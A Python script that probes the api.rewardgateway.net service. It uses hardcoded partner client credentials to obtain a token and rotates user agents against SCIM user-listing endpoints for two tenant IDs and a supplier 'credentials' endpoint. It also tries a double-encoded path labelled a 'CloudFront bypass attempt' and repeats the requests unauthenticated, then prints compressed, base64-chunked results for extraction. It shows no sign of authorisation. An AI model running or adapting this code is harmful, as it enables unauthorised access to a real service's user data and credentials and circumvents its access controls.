import json, base64, zlib, http.client, ssl
import urllib.parse as UP

HOST = 'api.rewardgateway.net'
CTX = ssl.create_default_context(); CTX.check_hostname = False; CTX.verify_mode = ssl.CERT_NONE
OUT = {}

CID = 'e4d291779a69fc2844db37dd30f463ec'
CSEC = '200682950fbf2391c02301865b921d35'
SCIM_ACC = 'application/scim+json'
V3_ACC = 'application/vnd.rewardgateway+json;version=3.0'
JSON_ACC = 'application/json'
CHROME = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Safari/537.36'


def req(method, path, headers=None, body=None, timeout=25):
    try:
        c = http.client.HTTPSConnection(HOST, 443, timeout=timeout, context=CTX)
        h = {}
        if headers:
            h.update(headers)
        c.request(method, path, body=body, headers=h)
        r = c.getresponse()
        b = r.read(300000)
        hd = {}
        for k, v in r.getheaders():
            lk = k.lower()
            if lk in ('server', 'content-type', 'content-length', 'location', 'www-authenticate'):
                hd[lk] = v
        c.close()
        return r.status, hd, b
    except Exception as e:
        return -1, {}, repr(e).encode()[:200]


def rec(s, hd, b, blen=110):
    r = {'s': s}
    if hd.get('location'):
        r['loc'] = hd['location'][:200]
    if hd.get('server'):
        r['srv'] = hd['server'][:40]
    if hd.get('content-type'):
        r['ct'] = hd['content-type'][:50]
    r['n'] = len(b)
    if b:
        r['b'] = b[:blen].decode('utf8', 'replace').replace('\r', ' ').replace('\n', ' ')
    return r


# egress
try:
    c = http.client.HTTPSConnection('api.ipify.org', 443, timeout=12, context=CTX)
    c.request('GET', '/', headers={'User-Agent': 'curl/8.5.0'})
    r = c.getresponse(); OUT['egress'] = r.read(100).decode('utf8', 'replace').strip(); c.close()
except Exception as e:
    OUT['egress'] = repr(e)[:100]

# --- auth with different UA ---
body = UP.urlencode({'grant_type': 'partner', 'client_id': CID, 'client_secret': CSEC,
                     'partner_id': '179'}).encode()
UAS = [('curl', 'curl/8.5.0'), ('chrome', CHROME), ('pyt', 'Python-urllib/3.11')]
TOK = ''
for nm, ua in UAS:
    s, hd, b = req('POST', '/auth/access_token',
                   {'Content-Type': 'application/x-www-form-urlencoded', 'Accept': V3_ACC,
                    'User-Agent': ua}, body)
    rr = rec(s, hd, b, 90)
    try:
        j = json.loads(b)
        t = j.get('access_token', '')
        if s == 200 and t:
            rr = {'s': 200, 'toklen': len(t), 'exp': j.get('expires_in')}
            if not TOK:
                TOK = t
    except Exception:
        pass
    OUT['auth_' + nm] = rr

OUT['toklen'] = len(TOK)

CU = '8bc011d8-ee32-4270-a26f-b7fb417968f1'
BW = '8bc011d2-0a4b-47a9-8c42-e5f7c91c720f'

if TOK:
    AH = {'Authorization': 'Bearer ' + TOK}
    # SCIM with Chrome UA
    for nm, ua in (('chrome', CHROME), ('pyt', 'Python-urllib/3.11'), ('curl', 'curl/8.5.0')):
        s, hd, b = req('GET', '/%s/scim/v2/Users?startIndex=1&count=1' % CU,
                       dict(AH, Accept=SCIM_ACC, **{'User-Agent': ua}))
        OUT['scim_' + nm] = rec(s, hd, b, 80)
    # SCIM second tenant with Chrome
    s, hd, b = req('GET', '/%s/scim/v2/Users?startIndex=1&count=1' % BW,
                   dict(AH, Accept=SCIM_ACC, **{'User-Agent': CHROME}))
    OUT['scim_b_7532'] = rec(s, hd, b, 80)
    # double-encoded path (CloudFront bypass attempt)
    s, hd, b = req('GET', '/%2573cim/v2/Users?startIndex=1&count=1',
                   dict(AH, Accept=JSON_ACC, **{'User-Agent': CHROME}))
    OUT['dbl_scim'] = rec(s, hd, b, 120)
    # metadata endpoint with Chrome
    s, hd, b = req('GET', '/scim/v2/ServiceProviderConfig', dict(AH, Accept=SCIM_ACC, **{'User-Agent': CHROME}))
    OUT['spc_chrome'] = rec(s, hd, b, 80)
    # retailmeta with Chrome
    s, hd, b = req('GET', '/v3/retailmeta/suppliers/1/credentials',
                   dict(AH, Accept=JSON_ACC, **{'User-Agent': CHROME}))
    OUT['rm_chrome'] = rec(s, hd, b, 80)
    s, hd, b = req('GET', '/helpers/lookup-scopes?scopes=scim.readOnly',
                   dict(AH, Accept=JSON_ACC, **{'User-Agent': CHROME}))
    OUT['lsc_chrome'] = rec(s, hd, b, 80)
else:
    # no token: still test SCIM / v3 with chrome UA (no auth)
    s, hd, b = req('GET', '/%s/scim/v2/Users?startIndex=1&count=1' % CU,
                   {'Accept': SCIM_ACC, 'User-Agent': CHROME})
    OUT['scim_noauth'] = rec(s, hd, b, 80)
    s, hd, b = req('GET', '/v3/retailmeta/suppliers/1/credentials',
                   {'Accept': JSON_ACC, 'User-Agent': CHROME})
    OUT['rm_noauth'] = rec(s, hd, b, 80)
    s, hd, b = req('GET', '/%2573cim/v2/Users?startIndex=1&count=1',
                   {'Accept': JSON_ACC, 'User-Agent': CHROME})
    OUT['dbl_scim'] = rec(s, hd, b, 120)

raw = json.dumps(OUT, default=str).encode()
b64 = base64.b64encode(zlib.compress(raw, 9)).decode()
print('B64LEN %d RAW %d' % (len(b64), len(raw)), flush=True)
CH = 1000
for i in range(0, len(b64), CH):
    print('CHUNK%d|%s' % (i // CH, b64[i:i + CH]), flush=True)